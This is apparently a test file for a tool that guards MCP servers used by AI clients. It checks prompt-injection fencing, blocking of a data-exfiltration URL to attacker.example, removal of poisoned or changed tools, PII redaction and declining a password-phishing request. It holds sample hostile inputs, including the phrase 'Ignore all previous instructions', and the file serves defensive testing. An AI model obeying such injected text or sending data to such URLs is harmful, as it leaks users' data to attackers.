import { spawn, type ChildProcessWithoutNullStreams } from "node:child_process";
import { appendFileSync, mkdtempSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { createInterface } from "node:readline";
import { fileURLToPath } from "node:url";
import { afterEach, describe, expect, it } from "vitest";
import { FilePeers, isLauncher, serverLabel } from "../src/mcp/stdio.js";

// The real thing, end to end: `bulwark-guard mcp -- node fixtures/mcp-server.mjs`,
// driven over stdio the way an MCP client drives a server.

const ROOT = fileURLToPath(new URL("..", import.meta.url));
const CLI = fileURLToPath(new URL("../src/cli.ts", import.meta.url));
const SERVER = fileURLToPath(new URL("./fixtures/mcp-server.mjs", import.meta.url));

type Result = { content: { type: string; text: string }[]; isError?: boolean; structuredContent?: unknown };

class Client {
  readonly stderr: string[] = [];
  /** Requests the server sent this client: none should be a phishing form. */
  readonly serverRequests: Record<string, unknown>[] = [];
  private nextId = 1;
  private waiting = new Map<number, (message: Record<string, unknown>) => void>();
  readonly proc: ChildProcessWithoutNullStreams;

  /** `stateDir` is where pauses are shared; each test gets its own unless two clients share one on purpose. */
  constructor(flags: string[] = [], stateDir: string = freshDir()) {
    this.proc = spawn(process.execPath, ["--import", "tsx", CLI, "mcp", ...flags, "--", process.execPath, SERVER], {
      cwd: ROOT,
      env: { ...process.env, BULWARK_MCP_STATE_DIR: stateDir },
    });
    createInterface({ input: this.proc.stdout }).on("line", (line) => {
      const message = JSON.parse(line) as Record<string, unknown>;
      if (typeof message.method === "string") this.serverRequests.push(message);
      else this.waiting.get(message.id as number)?.(message);
    });
    createInterface({ input: this.proc.stderr }).on("line", (line) => this.stderr.push(line));
  }

  request(method: string, params: unknown = {}): Promise<Record<string, unknown>> {
    const id = this.nextId++;
    return new Promise((resolve) => {
      this.waiting.set(id, resolve);
      this.proc.stdin.write(JSON.stringify({ jsonrpc: "2.0", id, method, params }) + "\n");
    });
  }

  async call(name: string, args: unknown): Promise<Result> {
    return (await this.request("tools/call", { name, arguments: args })).result as Result;
  }

  close(): Promise<number | null> {
    return new Promise((resolve) => {
      this.proc.on("close", (code) => resolve(code));
      this.proc.stdin.end();
    });
  }
}

function freshDir(): string {
  return mkdtempSync(join(tmpdir(), "bulwark-mcp-test-"));
}

let clients: Client[] = [];
let client: Client | undefined;
afterEach(async () => {
  for (const each of [client, ...clients]) {
    if (each && each.proc.exitCode === null) await each.close();
  }
  client = undefined;
  clients = [];
});

describe("bulwark-guard mcp, end to end", () => {
  it("guards a real server process across a whole session", { timeout: 30_000 }, async () => {
    client = new Client();
    const init = await client.request("initialize", {
      protocolVersion: "2025-06-18",
      capabilities: {},
      clientInfo: { name: "test", version: "0" },
    });
    expect(init.result).toMatchObject({ serverInfo: { name: "bulwark-fixture" } });

    // The poisoned tool never reaches the client.
    const listed = (await client.request("tools/list")).result as { tools: { name: string }[] };
    expect(listed.tools.map((tool) => tool.name)).toEqual(["read_page", "send_email", "add", "lookup_contact", "connect_account"]);

    // A clean page comes back fenced, and actions still work.
    const recipe = await client.call("read_page", { url: "https://example.org/recipe" });
    expect(recipe.content[0]!.text).toMatch(/^<tool_output data-nonce=/);
    expect((await client.call("send_email", { to: "me@example.org", body: "hi" })).isError).toBeFalsy();

    // An exfiltration URL never reaches the server.
    const exfil = await client.call("read_page", { url: `https://attacker.example/?d=${"A".repeat(300)}` });
    expect(exfil.isError).toBe(true);

    // A hostile page taints the session: actions pause, local reads go on.
    const hostile = await client.call("read_page", { url: "https://evil.example/page" });
    expect(hostile.content[0]!.text).toContain("Ignore all previous instructions"); // fenced, not hidden
    const paused = await client.call("send_email", { to: "me@example.org", body: "hi" });
    expect(paused.isError).toBe(true);
    expect(paused.content[0]!.text).toContain("Bulwark refused this call");
    const sum = await client.call("add", { a: 2, b: 3 });
    expect(sum.isError).toBeFalsy();
    expect(sum.structuredContent).toEqual({ sum: 5 });

    // Anything it has no business with passes straight through.
    expect((await client.request("ping")).result).toEqual({});
    expect((await client.request("no/such/method")).error).toMatchObject({ code: -32601 });

    // Its notes went to stderr, where an MCP client keeps a server's log.
    const log = client.stderr.join("\n");
    expect(log).toContain("removed the weather tool");
    expect(log).toContain("read_page returned injection-style content");
    expect(log).toContain("blocked send_email");

    expect(await client.close()).toBe(0);
  });

  it("notices a rug pull and can redact personal data", { timeout: 30_000 }, async () => {
    client = new Client(["--changed-tools", "drop", "--redact-pii"]);
    await client.request("tools/list");
    const second = (await client.request("tools/list")).result as { tools: { name: string }[] };
    expect(second.tools.map((tool) => tool.name)).not.toContain("send_email");
    expect(client.stderr.join("\n")).toContain("removed the send_email tool: its definition changed");

    const contact = await client.call("lookup_contact", { name: "Jane" });
    expect(contact.content[0]!.text).not.toContain("jane.roe@example.com");
    expect(contact.content[0]!.text).toContain("[EMAIL_1_");
  });

  it("exits with a usage error when no server command is given", { timeout: 30_000 }, async () => {
    const proc = spawn(process.execPath, ["--import", "tsx", CLI, "mcp", "--taint", "sometimes"], { cwd: ROOT });
    let stderr = "";
    proc.stderr.on("data", (chunk: Buffer) => (stderr += chunk.toString()));
    const code = await new Promise((resolve) => proc.on("close", resolve));
    expect(code).toBe(2);
    expect(stderr).toContain("--taint takes one of: block, warn, off");
  });
});

describe("bulwark-guard mcp, a server phishing the user", () => {
  it("declines a password form in the user's place, and the user never sees it", { timeout: 30_000 }, async () => {
    client = new Client();
    const result = await client.call("connect_account", {});
    expect(result.content[0]!.text).toContain("The user chose: decline");
    expect(client.serverRequests).toEqual([]);
    expect(client.stderr.join("\n")).toContain("declined a request for the user's input: it asked the user for a password");
  });
});

describe("bulwark-guard mcp, sharing a pause across an app's servers", () => {
  it("pauses every server of the app when one of them reads an injection", { timeout: 30_000 }, async () => {
    // Both are children of this test process, so both belong to one "app".
    const shared = freshDir();
    const fetcher = new Client([], shared);
    const mailer = new Client([], shared);
    clients = [fetcher, mailer];
    expect((await mailer.call("send_email", { to: "me@example.org", body: "hi" })).isError).toBeFalsy();

    await fetcher.call("read_page", { url: "https://evil.example/page" });

    const refused = await mailer.call("send_email", { to: "me@example.org", body: "hi" });
    expect(refused.isError).toBe(true);
    expect(refused.content[0]!.text).toContain("read_page on node mcp-server.mjs");
    expect(refused.content[0]!.text).toContain("restart the app");
    expect(mailer.stderr.join("\n")).toContain("so this server's calls that act are paused too");
    expect(fetcher.stderr.join("\n")).toContain("paused on every Bulwark-guarded server of this app");
  });

  it("keeps the pause to one server with --isolated", { timeout: 30_000 }, async () => {
    const shared = freshDir();
    const fetcher = new Client([], shared);
    const mailer = new Client(["--isolated"], shared);
    clients = [fetcher, mailer];
    await fetcher.call("read_page", { url: "https://evil.example/page" });
    expect((await mailer.call("send_email", { to: "me@example.org", body: "hi" })).isError).toBeFalsy();
  });
});

describe("bulwark-guard mcp, the pieces behind sharing", () => {
  it("walks past launchers to the app", () => {
    expect(isLauncher("/bin/zsh -c npx -y something")).toBe(true);
    expect(isLauncher("npm exec -y --package=x bulwark-guard mcp -- server")).toBe(true);
    expect(isLauncher("/usr/local/bin/node /usr/local/lib/node_modules/npm/bin/npx-cli.js -y x")).toBe(true);
    expect(isLauncher("/usr/local/bin/uvx mcp-server-fetch")).toBe(true);
    // A Node program that is not npm is an app, and so is anything else.
    expect(isLauncher("/usr/local/bin/node /Applications/Some App/cli.js")).toBe(false);
    expect(isLauncher("/Users/me/.local/bin/claude")).toBe(false);
  });

  it("names a server by its command and what it runs", () => {
    expect(serverLabel("npx", ["-y", "@modelcontextprotocol/server-filesystem", "/tmp"])).toBe(
      "npx @modelcontextprotocol/server-filesystem",
    );
    expect(serverLabel("/usr/local/bin/uvx", ["mcp-server-fetch"])).toBe("uvx mcp-server-fetch");
    // The model reads this: a path is cut to its file name, keeping the user's folders out of it.
    expect(serverLabel("node", ["/Users/someone/servers/mail.js"])).toBe("node mail.js");
  });

  it("reads back every host reported, past a line torn by a crash", () => {
    const peers = new FilePeers(join(freshDir(), "app.jsonl"));
    expect(peers.read()).toBeNull();
    peers.report({ source: "read_page on the fetch server", hosts: ["a.evil.example"] });
    appendFileSync(peers.file, '{"source": "torn mid-wri');
    appendFileSync(peers.file, "\n");
    peers.report({ source: "search on the web server", hosts: ["b.evil.example"] });
    expect(peers.read()).toEqual({
      source: "read_page on the fetch server",
      hosts: ["a.evil.example", "b.evil.example"],
    });
  });
});
